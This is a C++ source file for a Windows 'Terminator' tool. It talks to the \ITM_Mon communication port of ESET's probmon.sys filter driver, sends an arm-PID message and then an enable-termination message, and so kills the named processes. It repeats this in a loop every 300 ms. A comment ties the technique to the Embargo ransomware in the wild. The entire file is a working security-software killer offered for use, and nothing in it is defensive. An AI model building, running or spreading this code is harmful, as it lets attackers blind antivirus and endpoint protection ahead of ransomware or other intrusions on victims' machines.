#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

// ESET probmon.sys (ITM System File Filter, "ITM_Mon") minifilter.
// Kill = two FilterSendMessage calls on \ITM_Mon, in order:
//   1) CommandSetPidToTerminate     { u32 commandType=3, u32 pidToKill }        (8 bytes)
//   2) CommandEnableTermination     { u32 commandType=1, u32 dataCount=1,
//                                     u32 myPid (caller) }                      (12 bytes)
// The second message triggers termination of the PID armed by the first.
// FilterLoad("probmon") is only needed when the driver is not resident; not fatal here.
// Verified against: https://github.com/gavz/s4killer (src/main.rs)

namespace {
    constexpr const wchar_t* PORT_NAME = L"\\ITM_Mon";
    constexpr const wchar_t* SERVICE_NAME = L"probmon";

    typedef NTSTATUS (WINAPI *FnFilterConnect)(const wchar_t*, DWORD, const void*, DWORD, const void*, HANDLE*);
    typedef NTSTATUS (WINAPI *FnFilterSend)(HANDLE, const void*, DWORD, void*, DWORD, DWORD*);
    typedef NTSTATUS (WINAPI *FnFilterLoad)(const wchar_t*);

    struct CommandSetPidToTerminate {
        DWORD commandType; // 3
        DWORD pidToKill;
    };

    struct CommandEnableTermination {
        DWORD commandType; // 1
        DWORD dataCount;   // 1
        DWORD myPid;       // caller PID
    };

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    HMODULE hFlt = LoadLibraryW(L"fltlib.dll");
    if (!hFlt) {
        printf("[-] Failed to load fltlib.dll. Error: %lu\n", GetLastError());
        return;
    }
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pConnect = (FnFilterConnect)GetProcAddress(hFlt, "FilterConnectCommunicationPort");
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pSend = (FnFilterSend)GetProcAddress(hFlt, "FilterSendMessage");
    #pragma GCC diagnostic pop
    auto pLoad = (FnFilterLoad)GetProcAddress(hFlt, "FilterLoad");
    if (!pConnect || !pSend) {
        printf("[-] fltlib.dll exports not found. Error: %lu\n", GetLastError());
        return;
    }

    // Best-effort driver load: the port can already be present (ITW Embargo
    // loads the same driver under renamed services). Not fatal either way.
    if (pLoad) {
        NTSTATUS st = pLoad(SERVICE_NAME);
        if (st == 0) {
            printf("[+] FilterLoad(%ls) succeeded.\n", SERVICE_NAME);
        } else {
            printf("[*] FilterLoad(%ls): 0x%08lX (non-fatal, driver may already be loaded)\n",
                   SERVICE_NAME, (unsigned long)st);
        }
    } else {
        printf("[*] FilterLoad export not found (non-fatal).\n");
    }

    HANDLE hPort = INVALID_HANDLE_VALUE;
    NTSTATUS hr = pConnect(PORT_NAME, 0, nullptr, 0, nullptr, &hPort);
    if (hr != 0 || hPort == INVALID_HANDLE_VALUE) {
        printf("[-] FilterConnectCommunicationPort(%ls) failed. Status: 0x%08lX\n",
               PORT_NAME, (unsigned long)hr);
        return;
    }
    printf("[+] Connected to %ls. Monitoring for processes...\n", PORT_NAME);

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            DWORD bytesReturned = 0;

            CommandSetPidToTerminate arm;
            arm.commandType = 3;
            arm.pidToKill = pid;
            printf("[*] Arming PID %lu (commandType=3)...\n", pid);
            hr = pSend(hPort, &arm, sizeof(arm), nullptr, 0, &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage(arm) failed for PID %lu. Status: 0x%08lX\n",
                       pid, (unsigned long)hr);
                continue;
            }

            CommandEnableTermination fire;
            fire.commandType = 1;
            fire.dataCount = 1;
            fire.myPid = GetCurrentProcessId();
            hr = pSend(hPort, &fire, sizeof(fire), nullptr, 0, &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage(enable) failed for PID %lu. Status: 0x%08lX\n",
                       pid, (unsigned long)hr);
            } else {
                printf("[+] Success! Termination sequence sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
